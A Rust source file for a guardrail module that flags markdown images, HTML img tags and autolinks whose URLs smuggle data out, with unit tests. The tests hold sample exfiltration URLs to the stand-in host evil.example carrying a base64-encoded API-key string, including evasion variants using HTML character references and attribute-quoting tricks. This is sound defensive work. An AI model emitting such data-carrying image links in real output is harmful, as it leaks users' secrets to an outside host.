// SPDX-License-Identifier: Apache-2.0
// Copyright (C) 2026 Busbar Inc and contributors

//! `exfil.markdown`: markdown images, HTML images and links whose URL carries data (GUARDRAILS §4.3).
//!
//! The finding range is the whole image or link, so a strip action removes it. Params:
//! `{"allow_hosts": ["cdn.example.com"]}` exempts those hosts and their subdomains.

use std::collections::HashMap;

use url::Url;

use super::{ModFinding, ModuleInstance, OpenCx, ScanCx};

/// The module name.
pub const NAME: &str = "exfil_markdown";

/// Longest link label (CommonMark allows 999 characters).
const MAX_LABEL: usize = 999;
const MAX_URL: usize = 4096;
const MAX_TITLE: usize = 1024;
const MAX_PARAMS: usize = 8;
const MAX_QUERY: usize = 256;

struct Instance {
    allow: Vec<String>,
}

/// The `allow_hosts` param, each entry IDNA-normalised (lowercase punycode, no trailing dot) the way the `url`
/// crate spells the host it is compared with.
fn parse_allow(params: &serde_json::Value) -> Result<Vec<String>, String> {
    let mut allow = Vec::new();
    match params {
        serde_json::Value::Null => {}
        serde_json::Value::Object(m) => {
            for (k, v) in m {
                if k != "allow_hosts" {
                    return Err(format!("unknown param `{k}` (expected `allow_hosts`)"));
                }
                let serde_json::Value::Array(items) = v else {
                    return Err("`allow_hosts` must be an array of host names".to_owned());
                };
                for it in items {
                    let Some(s) = it.as_str() else {
                        return Err("`allow_hosts` entries must be strings".to_owned());
                    };
                    let h = s.trim().trim_start_matches("*.").trim_end_matches('.');
                    let bad = || format!("`allow_hosts` entry `{s}` is not a bare host name");
                    if h.is_empty()
                        || h.bytes().any(|b| {
                            b.is_ascii_whitespace()
                                || matches!(b, b'/' | b':' | b'@' | b'?' | b'#' | b'\\')
                        })
                    {
                        return Err(bad());
                    }
                    let u = Url::parse(&format!("http://{h}/")).map_err(|_| bad())?;
                    let h = u
                        .host_str()
                        .map(|x| x.trim_end_matches('.').to_ascii_lowercase())
                        .unwrap_or_default();
                    if h.is_empty() {
                        return Err(bad());
                    }
                    allow.push(h);
                }
            }
        }
        _ => return Err("params must be an object".to_owned()),
    }
    Ok(allow)
}

/// Open the module.
pub fn open(cx: &OpenCx<'_>) -> Result<Box<dyn ModuleInstance>, String> {
    let allow = parse_allow(cx.params)?;
    Ok(Box::new(Instance { allow }))
}

impl ModuleInstance for Instance {
    fn scan(&self, text: &[u8], _cx: &ScanCx<'_>, out: &mut Vec<ModFinding>) {
        // Invalid UTF-8 (a stray byte, a window cut mid-character) is not a reason to skip the text: the
        // parsing below works on bytes, and each URL is taken up to its first invalid byte.
        let defs = definitions(text);
        let closes = bracket_pairs(text);
        // Img tags are not restarted inside an earlier tag, so each byte is scanned by at most one tag.
        let mut tag_until = 0usize;
        let mut i = 0;
        while i < text.len() {
            let Some(off) = memchr::memchr2(b'[', b'<', &text[i..]) else {
                break;
            };
            i += off;
            if text[i] == b'[' {
                self.bracket(text, i, &closes, &defs, out);
            } else {
                self.angle(text, i, &mut tag_until, out);
            }
            i += 1;
        }
    }
}

/// The valid UTF-8 prefix of `b`.
fn utf8_prefix(b: &[u8]) -> &str {
    match std::str::from_utf8(b) {
        Ok(s) => s,
        Err(e) => std::str::from_utf8(&b[..e.valid_up_to()]).unwrap_or_default(),
    }
}

impl Instance {
    /// Report the image or link when its URL carries data. `truncated`: the URL was longer than this module
    /// reads, which is itself data-carrying, so only the scheme and host are checked.
    fn emit(
        &self,
        out: &mut Vec<ModFinding>,
        variant: &str,
        start: usize,
        end: usize,
        url: &str,
        truncated: bool,
    ) {
        let url = decode_refs(url, variant == "html_img");
        if suspicious(&url, &self.allow, truncated) {
            out.push(ModFinding {
                variant: variant.to_owned(),
                start,
                end,
                confidence: if variant == "link" { 0.85 } else { 0.9 },
                decoded: false,
            });
        }
    }

    /// `[` at `i`: an inline or reference image, or an inline link.
    fn bracket(
        &self,
        t: &[u8],
        i: usize,
        closes: &HashMap<usize, usize>,
        defs: &HashMap<String, String>,
        out: &mut Vec<ModFinding>,
    ) {
        let image = i > 0 && t[i - 1] == b'!';
        let Some(&j) = closes.get(&i) else {
            return;
        };
        let start = if image { i - 1 } else { i };
        match t.get(j + 1) {
            Some(b'(') => {
                if let Some((us, ue, end, cut)) = parse_inline(t, j + 1) {
                    let v = if image { "image" } else { "link" };
                    self.emit(out, v, start, end, utf8_prefix(&t[us..ue]), cut);
                }
            }
            Some(b'[') if image => {
                let Some(&k) = closes.get(&(j + 1)) else {
                    return;
                };
                let label = if k == j + 2 {
                    &t[i + 1..j]
                } else {
                    &t[j + 2..k]
                };
                if let Some(u) = defs.get(&norm_label(label)) {
                    self.emit(out, "image", start, k + 1, u, false);
                }
            }
            _ if image => {
                if let Some(u) = defs.get(&norm_label(&t[i + 1..j])) {
                    self.emit(out, "image", start, j + 1, u, false);
                }
            }
            _ => {}
        }
    }

    /// `<` at `i`: an HTML img tag or an autolink. `tag_until`: the end of the last img tag scanned (an img
    /// tag inside it is part of its attributes, as in a browser).
    fn angle(&self, t: &[u8], i: usize, tag_until: &mut usize, out: &mut Vec<ModFinding>) {
        let rest = &t[i + 1..];
        if rest.len() > 3
            && rest[..3].eq_ignore_ascii_case(b"img")
            && (rest[3].is_ascii_whitespace() || rest[3] == b'/')
        {
            if i < *tag_until {
                return;
            }
            let end = tag_end(t, i);
            *tag_until = end.unwrap_or(t.len());
            let Some(end) = end else {
                return;
            };
            if let Some(src) = img_src(&t[i + 4..end - 1]) {
                self.emit(out, "html_img", i, end, &src, false);
            }
            return;
        }
        let lower_http = rest.len() > 8
            && (rest[..7].eq_ignore_ascii_case(b"http://")
                || rest[..8].eq_ignore_ascii_case(b"https://"));
        if lower_http {
            // No length cap: the scan stops at the next `<`, so autolink scans never overlap.
            for (k, &c) in rest.iter().enumerate() {
                if c == b'>' {
                    self.emit(
                        out,
                        "link",
                        i,
                        i + 1 + k + 1,
                        utf8_prefix(&rest[..k]),
                        false,
                    );
                    return;
                }
                if c.is_ascii_whitespace() || c == b'<' {
                    return;
                }
            }
        }
    }
}

/// The `]` matching the `[` at `open`, within `max` bytes.
fn match_bracket(t: &[u8], open: usize, max: usize) -> Option<usize> {
    let mut depth = 1usize;
    let mut k = open + 1;
    let limit = t.len().min(open + 1 + max);
    while k < limit {
        match t[k] {
            b'\\' => k += 1,
            b'[' => depth += 1,
            b']' => {
                depth -= 1;
                if depth == 0 {
                    return Some(k);
                }
            }
            _ => {}
        }
        k += 1;
    }
    None
}

/// The matching `]` of every `[` in the text, in one linear pass (backslash escapes honoured). Image and link
/// text has no length limit, so the match is not capped.
fn bracket_pairs(t: &[u8]) -> HashMap<usize, usize> {
    let mut m = HashMap::new();
    let mut stack: Vec<usize> = Vec::new();
    let mut k = 0;
    while k < t.len() {
        match t[k] {
            b'\\' => k += 1,
            b'[' => stack.push(k),
            b']' => {
                if let Some(o) = stack.pop() {
                    m.insert(o, k);
                }
            }
            _ => {}
        }
        k += 1;
    }
    m
}

fn is_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\r')
}

/// Parse `(dest "title")` starting at the `(`. Returns (dest start, dest end, end after `)`, truncated). A
/// destination longer than `MAX_URL` is cut there and returned as truncated, with the image ending at the cut;
/// a title longer than `MAX_TITLE` ends the image at the cut. Neither makes the image disappear.
fn parse_inline(t: &[u8], open: usize) -> Option<(usize, usize, usize, bool)> {
    let mut p = open + 1;
    while p < t.len() && is_ws(t[p]) {
        p += 1;
    }
    let (us, ue);
    if t.get(p) == Some(&b'<') {
        us = p + 1;
        let mut k = us;
        while k < t.len() && k - us < MAX_URL && t[k] != b'>' && t[k] != b'\n' && t[k] != b'<' {
            k += 1;
        }
        if k - us >= MAX_URL && k < t.len() {
            return Some((us, k, k, true));
        }
        if t.get(k) != Some(&b'>') {
            return None;
        }
        ue = k;
        p = k + 1;
    } else {
        us = p;
        let mut depth = 0usize;
        while p < t.len() && p - us < MAX_URL {
            let c = t[p];
            if is_ws(c) || c < 0x20 {
                break;
            }
            if c == b'\\' {
                p += 2;
                continue;
            }
            if c == b'(' {
                depth += 1;
            } else if c == b')' {
                if depth == 0 {
                    break;
                }
                depth -= 1;
            }
            p += 1;
        }
        if p > t.len() || p == us {
            return None;
        }
        if p - us >= MAX_URL && p < t.len() {
            return Some((us, p, p, true));
        }
        ue = p;
    }
    while p < t.len() && is_ws(t[p]) {
        p += 1;
    }
    if let Some(&q) = t.get(p) {
        if q == b'"' || q == b'\'' || q == b'(' {
            let close = if q == b'(' { b')' } else { q };
            let limit = t.len().min(p + 1 + MAX_TITLE);
            match memchr::memchr(close, &t[p + 1..limit]) {
                Some(k) => {
                    p = p + 1 + k + 1;
                    while p < t.len() && is_ws(t[p]) {
                        p += 1;
                    }
                }
                None if limit < t.len() => return Some((us, ue, limit, false)),
                None => return None,
            }
        }
    }
    if t.get(p) == Some(&b')') {
        Some((us, ue, p + 1, false))
    } else {
        None
    }
}

/// HTML tokenizer states inside a start tag (WHATWG 13.2.5), as far as they decide where the tag ends.
#[derive(Clone, Copy)]
enum TagState {
    /// The tag name.
    Name,
    /// Before an attribute name (also after a quoted value and after `/`).
    BeforeAttr,
    /// An attribute name: `=` here starts its value; quotes are ordinary.
    Attr,
    /// Whitespace after an attribute name.
    AfterAttr,
    /// After `=`, before the value: only here does a quote open a quoted value.
    BeforeValue,
    /// A value quoted with this byte.
    Quoted(u8),
    /// An unquoted value: runs to whitespace or `>`; quotes and `=` are ordinary.
    Unquoted,
}

/// The end (exclusive) of the HTML tag starting at `<` at `i`, honouring quoted attribute values. As in the
/// HTML tokenizer, a quote opens a value only right after an attribute name's `=` (and optional whitespace);
/// in a tag or attribute name, an unquoted value, or a leading `=`, it is an ordinary character. `None` when
/// the text ends inside the tag.
fn tag_end(t: &[u8], i: usize) -> Option<usize> {
    let mut st = TagState::Name;
    let mut k = i + 1;
    while k < t.len() {
        let c = t[k];
        if c == b'>' && !matches!(st, TagState::Quoted(_)) {
            return Some(k + 1);
        }
        st = match st {
            TagState::Name | TagState::BeforeAttr if is_ws(c) || c == b'/' => TagState::BeforeAttr,
            TagState::Name => TagState::Name,
            // A `=` here starts an attribute name.
            TagState::BeforeAttr => TagState::Attr,
            TagState::Attr if is_ws(c) => TagState::AfterAttr,
            TagState::Attr if c == b'/' => TagState::BeforeAttr,
            TagState::Attr | TagState::AfterAttr if c == b'=' => TagState::BeforeValue,
            TagState::Attr => TagState::Attr,
            TagState::AfterAttr if is_ws(c) => TagState::AfterAttr,
            TagState::AfterAttr if c == b'/' => TagState::BeforeAttr,
            TagState::AfterAttr => TagState::Attr,
            TagState::BeforeValue if is_ws(c) => TagState::BeforeValue,
            TagState::BeforeValue if c == b'"' || c == b'\'' => TagState::Quoted(c),
            TagState::BeforeValue => TagState::Unquoted,
            TagState::Quoted(q) if c == q => TagState::BeforeAttr,
            TagState::Quoted(q) => TagState::Quoted(q),
            TagState::Unquoted if is_ws(c) => TagState::BeforeAttr,
            TagState::Unquoted => TagState::Unquoted,
        };
        k += 1;
    }
    None
}

/// The `src` attribute value in the attribute text of an img tag.
fn img_src(attrs: &[u8]) -> Option<String> {
    let mut p = 0;
    while p < attrs.len() {
        while p < attrs.len() && (is_ws(attrs[p]) || attrs[p] == b'/') {
            p += 1;
        }
        let ns = p;
        // A `=` that starts an attribute name is part of the name (HTML tokenizer).
        if attrs.get(p) == Some(&b'=') {
            p += 1;
        }
        while p < attrs.len() && !is_ws(attrs[p]) && attrs[p] != b'=' && attrs[p] != b'/' {
            p += 1;
        }
        let name = &attrs[ns..p];
        while p < attrs.len() && is_ws(attrs[p]) {
            p += 1;
        }
        if attrs.get(p) != Some(&b'=') {
            continue;
        }
        p += 1;
        while p < attrs.len() && is_ws(attrs[p]) {
            p += 1;
        }
        let (vs, ve);
        match attrs.get(p) {
            Some(&q) if q == b'"' || q == b'\'' => {
                vs = p + 1;
                let k = memchr::memchr(q, &attrs[vs..]).map_or(attrs.len(), |k| vs + k);
                ve = k;
                p = (k + 1).min(attrs.len());
            }
            Some(_) => {
                vs = p;
                while p < attrs.len() && !is_ws(attrs[p]) {
                    p += 1;
                }
                ve = p;
            }
            None => return None,
        }
        if name.eq_ignore_ascii_case(b"src") {
            return Some(utf8_prefix(&attrs[vs..ve]).to_owned());
        }
    }
    None
}

fn norm_label(l: &[u8]) -> String {
    let s = String::from_utf8_lossy(l);
    s.split_whitespace()
        .map(str::to_lowercase)
        .collect::<Vec<_>>()
        .join(" ")
}

/// Reference definitions (`[label]: url`) in the text.
fn definitions(t: &[u8]) -> HashMap<String, String> {
    let mut m = HashMap::new();
    if memchr::memmem::find(t, b"]:").is_none() {
        return m;
    }
    for line in t.split(|&b| b == b'\n') {
        let mut p = 0;
        while p < line.len() && p < 3 && line[p] == b' ' {
            p += 1;
        }
        if line.get(p) != Some(&b'[') {
            continue;
        }
        let Some(j) = match_bracket(line, p, MAX_LABEL) else {
            continue;
        };
        if line.get(j + 1) != Some(&b':') {
            continue;
        }
        let mut q = j + 2;
        while q < line.len() && is_ws(line[q]) {
            q += 1;
        }
        let (us, ue);
        if line.get(q) == Some(&b'<') {
            us = q + 1;
            let Some(k) = memchr::memchr(b'>', &line[us..]) else {
                continue;
            };
            ue = us + k;
        } else {
            us = q;
            let mut k = q;
            while k < line.len() && !is_ws(line[k]) {
                k += 1;
            }
            ue = k;
        }
        if ue > us {
            // Taken up to its first invalid byte, like inline destinations.
            let u = utf8_prefix(&line[us..ue]);
            if !u.is_empty() {
                m.entry(norm_label(&line[p + 1..j]))
                    .or_insert_with(|| u.to_owned());
            }
        }
    }
    m
}

fn shannon(b: &[u8]) -> f32 {
    if b.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 256];
    for &c in b {
        counts[c as usize] += 1;
    }
    let n = b.len() as f32;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f32 / n;
            -p * p.log2()
        })
        .sum()
}

/// A base64-, base64url- or hex-looking token of at least `min` characters.
fn datalike(s: &str, min: usize) -> bool {
    let s = s.trim_end_matches('=');
    let b = s.as_bytes();
    if b.len() < min {
        return false;
    }
    let (mut up, mut lo, mut dg) = (false, false, false);
    let mut dashes = 0usize;
    for &c in b {
        match c {
            b'A'..=b'Z' => up = true,
            b'a'..=b'z' => lo = true,
            b'0'..=b'9' => dg = true,
            b'-' => dashes += 1,
            b'+' | b'/' | b'_' => {}
            _ => return false,
        }
    }
    if b.len() >= 32 && b.iter().all(u8::is_ascii_hexdigit) {
        return true;
    }
    up && lo && dg && dashes * 6 <= b.len() && shannon(b) >= 3.5
}

fn value_suspicious(v: &str) -> bool {
    v.len() >= 64 || datalike(v, 24) || (v.len() >= 32 && v.contains(' '))
}

/// Decode HTML character references (`&#58;`, `&#x3a;`, `&amp;`, `&colon;`…), which browsers and CommonMark
/// renderers decode in a URL before fetching it. `html`: the URL is an HTML attribute value, where a numeric
/// reference needs no `;`.
fn decode_refs(s: &str, html: bool) -> String {
    if !s.contains('&') {
        return s.to_owned();
    }
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(p) = rest.find('&') {
        out.push_str(&rest[..p]);
        rest = &rest[p..];
        match char_ref(rest, html) {
            Some((c, n)) => {
                out.push(c);
                rest = &rest[n..];
            }
            None => {
                out.push('&');
                rest = &rest[1..];
            }
        }
    }
    out.push_str(rest);
    out
}

/// The character a `;`-terminated reference at the start of `s` (which starts with `&`) stands for, and the
/// reference's length. Named references cover those that can spell or hide URL syntax. With `html`, a numeric
/// reference may also end at its first non-digit, as the HTML tokenizer reads attribute values.
fn char_ref(s: &str, html: bool) -> Option<(char, usize)> {
    if html {
        if let Some(r) = s.strip_prefix("&#") {
            let (hex, digits) = match r.strip_prefix(['x', 'X']) {
                Some(h) => (true, h),
                None => (false, r),
            };
            let n = digits
                .bytes()
                .take_while(|b| {
                    if hex {
                        b.is_ascii_hexdigit()
                    } else {
                        b.is_ascii_digit()
                    }
                })
                .count();
            if n == 0 {
                return None;
            }
            let v = u32::from_str_radix(&digits[..n], if hex { 16 } else { 10 }).ok()?;
            let c = char::from_u32(v)?;
            let semi = usize::from(digits.as_bytes().get(n) == Some(&b';'));
            return Some((c, s.len() - digits.len() + n + semi));
        }
    }
    let semi = s.bytes().take(34).position(|b| b == b';')?;
    let body = &s[1..semi];
    let c = if let Some(num) = body.strip_prefix('#') {
        let v = match num.strip_prefix(['x', 'X']) {
            Some(h) => u32::from_str_radix(h, 16).ok()?,
            None => num.parse::<u32>().ok()?,
        };
        char::from_u32(v)?
    } else {
        match body {
            "amp" => '&',
            "lt" => '<',
            "gt" => '>',
            "quot" => '"',
            "apos" => '\'',
            "colon" => ':',
            "sol" => '/',
            "bsol" => '\\',
            "quest" => '?',
            "equals" => '=',
            "period" => '.',
            "num" => '#',
            "percnt" => '%',
            "plus" => '+',
            "commat" => '@',
            "lpar" => '(',
            "rpar" => ')',
            _ => return None,
        }
    };
    Some((c, semi + 1))
}

/// Whether the URL is an absolute http(s) URL that carries data, and its host is not allowed. A `truncated`
/// URL (longer than this module reads) carries data by its length alone.
fn suspicious(raw: &str, allow: &[String], truncated: bool) -> bool {
    let raw = raw.trim();
    let owned;
    let s = if raw.starts_with("//") {
        owned = format!("https:{raw}");
        owned.as_str()
    } else {
        raw
    };
    let Ok(u) = Url::parse(s) else {
        return false;
    };
    if u.scheme() != "http" && u.scheme() != "https" {
        return false;
    }
    let Some(host) = u.host_str() else {
        return false;
    };
    let host = host.to_ascii_lowercase();
    if allow.iter().any(|a| {
        host == *a
            || (host.len() > a.len()
                && host.ends_with(a.as_str())
                && host.as_bytes()[host.len() - a.len() - 1] == b'.')
    }) {
        return false;
    }
    if truncated {
        return true;
    }
    if let Some(url::Host::Domain(d)) = u.host() {
        if d.split('.').any(|l| l.len() >= 40 || datalike(l, 32)) {
            return true;
        }
    }
    let mut n = 0usize;
    for (k, v) in u.query_pairs() {
        n += 1;
        if value_suspicious(&v) || datalike(&k, 24) {
            return true;
        }
    }
    if n >= MAX_PARAMS || u.query().map_or(0, str::len) >= MAX_QUERY {
        return true;
    }
    if let Some(f) = u.fragment() {
        if f.len() >= 48 || datalike(f, 24) {
            return true;
        }
    }
    if let Some(segs) = u.path_segments() {
        for seg in segs {
            let core = match seg.rfind('.') {
                Some(p) if seg.len() - p <= 6 => &seg[..p],
                _ => seg,
            };
            if datalike(core, 32) {
                return true;
            }
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::types::{Direction, SpanKind};

    const DATA: &str = "https://evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";

    fn run(allow: &[&str], text: &[u8]) -> Vec<(String, usize, usize)> {
        let inst = Instance {
            allow: allow.iter().map(|s| (*s).to_owned()).collect(),
        };
        let cx = ScanCx {
            kind: SpanKind::Assistant,
            direction: Direction::Output,
            path: "/",
            history: false,
            decoded: text,
        };
        let mut out = Vec::new();
        inst.scan(text, &cx, &mut out);
        out.into_iter()
            .map(|f| (f.variant, f.start, f.end))
            .collect()
    }

    #[test]
    fn r1_invalid_utf8_elsewhere_does_not_hide_an_image() {
        let img = format!("![x]({DATA})");
        let mut t = b"bad \xff byte ".to_vec();
        let at = t.len();
        t.extend_from_slice(img.as_bytes());
        t.extend_from_slice(b" cut \xe2\x82");
        assert_eq!(run(&[], &t), vec![("image".to_owned(), at, at + img.len())]);
    }

    #[test]
    fn r1_long_alt_text_does_not_hide_an_image() {
        let img = format!("![{}]({DATA})", "a".repeat(400));
        let f = run(&[], img.as_bytes());
        assert_eq!(f, vec![("image".to_owned(), 0, img.len())]);
    }

    #[test]
    fn r1_overlong_destination_is_reported_not_skipped() {
        let img = format!("![x](https://evil.example/{})", "a".repeat(MAX_URL + 100));
        let f = run(&[], img.as_bytes());
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].0.as_str(), f[0].1), ("image", 0));
        // An allowed host stays allowed even when cut.
        assert!(run(&["evil.example"], img.as_bytes()).is_empty());
    }

    #[test]
    fn r1_overlong_title_does_not_hide_an_image() {
        let img = format!("![x]({DATA} \"{}\")", "t".repeat(MAX_TITLE + 10));
        let f = run(&[], img.as_bytes());
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].0.as_str(), f[0].1), ("image", 0));
    }

    #[test]
    fn r1_long_img_tag_and_autolink_are_read() {
        let tag = format!("<img alt=\"{}\" src=\"{DATA}\">", "a".repeat(5000));
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
        let link = format!("<{DATA}&z={}>", "b".repeat(5000));
        assert_eq!(
            run(&[], link.as_bytes()),
            vec![("link".to_owned(), 0, link.len())]
        );
    }

    #[test]
    fn r1_apostrophe_in_unquoted_value_does_not_hide_an_img_tag() {
        let tag = format!("<img src=\"{DATA}\" alt=it's>");
        let t = format!("{tag} and more text");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
    }

    #[test]
    fn r1_character_references_are_decoded() {
        let tag =
            "<img src=\"https&#58;//evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY\">";
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
        let img = "![x](&#104;ttps&colon;//evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY)";
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![("image".to_owned(), 0, img.len())]
        );
        assert_eq!(decode_refs("a&amp;b&#x3A;&bogus;&", false), "a&b:&bogus;&");
    }

    #[test]
    fn r1_allow_hosts_are_idna_normalised() {
        let p = serde_json::json!({"allow_hosts": ["Bücher.de.", "*.cdn.example"]});
        let allow = parse_allow(&p).unwrap();
        assert_eq!(allow, vec!["xn--bcher-kva.de", "cdn.example"]);
        let img = "![x](https://bücher.de/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY)";
        let refs: Vec<&str> = allow.iter().map(String::as_str).collect();
        assert!(run(&refs, img.as_bytes()).is_empty());
        assert!(parse_allow(&serde_json::json!({"allow_hosts": ["a?b"]})).is_err());
    }

    const B64: &str = "c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";

    #[test]
    fn r1rev_quote_inside_an_unquoted_value_or_name_does_not_hide_img_tags() {
        // A quote inside an unquoted value is an ordinary character: the tag ends at `>`, and the next
        // tag is still read.
        let first = format!("<img src=https://evil.example/p.png?d='{B64}{B64}>");
        let second = format!("<img src=\"{DATA}\">");
        let t = format!("{first} text {second}");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![
                ("html_img".to_owned(), 0, first.len()),
                ("html_img".to_owned(), first.len() + 6, t.len()),
            ]
        );
        // A quote after a second `=` in an unquoted value, or in an attribute name that starts with `=`.
        for tag in [
            format!("<img alt=a=\" src={DATA}>"),
            format!("<img =' src={DATA}>"),
        ] {
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![("html_img".to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
    }

    #[test]
    fn r1rev_numeric_references_without_semicolon_are_decoded_in_img_src() {
        for src in [
            format!("https&#58//evil.example/p.png?d={B64}"),
            format!("https&#x3A//evil.example/p.png?d={B64}"),
            format!("&#104ttps://evil.example/p.png?d={B64}"),
        ] {
            let tag = format!("<img src=\"{src}\">");
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![("html_img".to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
        assert_eq!(
            decode_refs("https&#58//x&#x3A;y&#;", true),
            "https://x:y&#;"
        );
        // Markdown destinations still need the `;` (CommonMark).
        assert_eq!(decode_refs("https&#58//x", false), "https&#58//x");
    }

    #[test]
    fn r1rev_invalid_byte_in_img_src_or_definition_keeps_the_url_before_it() {
        let mut tag = format!("<img src=\"https://evil.example/p.png?d={B64}&n=caf").into_bytes();
        tag.extend_from_slice(b"\xe9\">");
        assert_eq!(run(&[], &tag), vec![("html_img".to_owned(), 0, tag.len())]);
        let mut t = format!("![c][1]\n[1]: https://evil.example/c.png?d={B64}").into_bytes();
        t.extend_from_slice(b"\xe9\n");
        assert_eq!(run(&[], &t), vec![("image".to_owned(), 0, 7)]);
    }
}
